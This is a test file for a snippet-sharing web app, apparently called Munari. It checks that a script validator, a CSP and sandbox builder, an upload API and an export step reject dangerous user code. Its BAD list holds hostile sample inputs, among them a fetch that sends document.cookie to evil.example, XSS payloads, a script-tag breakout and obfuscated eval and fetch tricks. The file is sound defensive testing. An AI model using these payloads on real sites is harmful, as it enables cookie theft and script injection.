import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { okJs, doc, sandboxFor, LIMITS } from '../public/assets/shared.js';
import { toRecord } from '../scripts/lib/export.mjs';
import { handle } from '../src/app.js';
import { memStore } from '../src/memstore.js';

const GOOD = [
  '',
  "const b=document.querySelector('.btn');b.addEventListener('click',()=>b.classList.toggle('on'));",
  "let n=0;setInterval(()=>{n=(n+1)%100;document.querySelector('o').textContent='$'+n},50);",
  "requestAnimationFrame(function f(t){document.body.style.setProperty('--t',t);requestAnimationFrame(f)});",
  "// fetch is only mentioned in a comment\nel.style.top = '4px'; el.parentElement.classList.add('x');",
  "const f=e=>{e.target.open=true};", // a property named open is fine
];
const BAD = [
  "fetch('https://evil.example/?'+document.cookie)",
  "new XMLHttpRequest()", "new WebSocket('wss://x')", "navigator.sendBeacon('/x')",
  "eval('1')", "new Function('return 1')()", "setTimeout('alert(1)',10)",
  "localStorage.setItem('a','b')", "document.cookie='a=b'",
  "window.top.location='https://x'", "parent.postMessage('x','*')", "location.href='https://x'", "window.open('https://x')",
  "window['fe'+'tch']('x')", "this['eval']('1')", "document.write('<b>')",
  "el.innerHTML='<img src=x onerror=1>'", "import('https://x/y.js')", "\\u0066etch('x')",
  "x='</script><script>alert(1)</script>'", "x='<!-- y'", "a.constructor.constructor('1')()",
  'x'.repeat(LIMITS.js + 1),
];

test('okJs accepts ordinary animation code and rejects network, storage, navigation and tricks', () => {
  for (const j of GOOD) assert.equal(okJs(j), true, j);
  for (const j of BAD) assert.equal(okJs(j), false, j);
});

test('doc adds a script and allows it in the CSP only for valid code', () => {
  const plain = doc('<b>x</b>', '', '');
  assert.doesNotMatch(plain, /<script|script-src/);
  const withJs = doc('<b>x</b>', '', 'document.title="a"');
  assert.match(withJs, /script-src 'unsafe-inline'/);
  assert.match(withJs, /default-src 'none'/);          // no connect-src: network stays blocked
  assert.match(withJs, /<script>document.title="a"<\/script>$/);
  assert.doesNotMatch(doc('<b>x</b>', '', "fetch('x')"), /<script|script-src/);
  assert.equal(sandboxFor({ js: 'let a=1' }), 'allow-scripts');
  assert.equal(sandboxFor({ js: "fetch('x')" }), '');
  assert.equal(sandboxFor({ js: '' }), '');
});

const KEY = 'k'.repeat(32);
const body = o => JSON.stringify({ username: 'alice', name: 'Pulse button', cat: 'Buttons', v: 40, html: '<button class="b">Go</button>', css: '.b{color:red}', license: true, ...o });
const post = (s, o) => handle(new Request('https://munari.test/api/components', { method: 'POST', headers: { 'content-type': 'application/json', 'cf-connecting-ip': '5.5.5.5' }, body: body(o) }), s, 1e12, { ALLOW_ANONYMOUS: '1', ADMIN_KEY: KEY });

test('the API stores a valid script, refuses a bad one, and the admin queue shows it', async () => {
  const s = memStore();
  const bad = await post(s, { js: "fetch('https://x')" });
  assert.equal(bad.status, 400);
  const ok = await post(s, { js: "document.querySelector('.b').onclick=()=>1" });
  assert.equal(ok.status, 201);
  const q = await handle(new Request('https://munari.test/api/admin/queue?status=pending', { headers: { authorization: 'Bearer ' + KEY, 'cf-connecting-ip': '9.9.9.9' } }), s, 1e12, { ADMIN_KEY: KEY });
  const d = await q.json();
  assert.equal(d.items.length, 1);
  assert.match(d.items[0].js, /onclick/);
  const none = await post(s, { username: 'bobby', name: 'No script', html: '<i>1</i>' });
  assert.equal(none.status, 201);
});

test('the weekly export keeps a clean script and drops a row whose script fails the check', () => {
  const row = { id: 'c' + 'a'.repeat(12), username: 'alice', name: 'Pulse', cat: 'Buttons', v: 40, html: '<b>x</b>', css: '', js: 'let a=1', created_at: 1, descr: '', tags: '' };
  assert.equal(toRecord(row).js, 'let a=1');
  assert.equal('js' in toRecord({ ...row, js: '' }), false);   // old shards stay byte-identical
  assert.equal(toRecord({ ...row, js: "fetch('x')" }), null);
});

test('the app uses the same script rules as the server', async () => {
  const app = readFileSync(new URL('../app/munari.html', import.meta.url), 'utf8');
  const blk = app.slice(app.indexOf('/*js:start*/'), app.indexOf('/*js:end*/'));
  const appOk = new Function(`${blk}; return okJs;`)();
  for (const j of [...GOOD, ...BAD]) assert.equal(appOk(j), okJs(j), j);
});
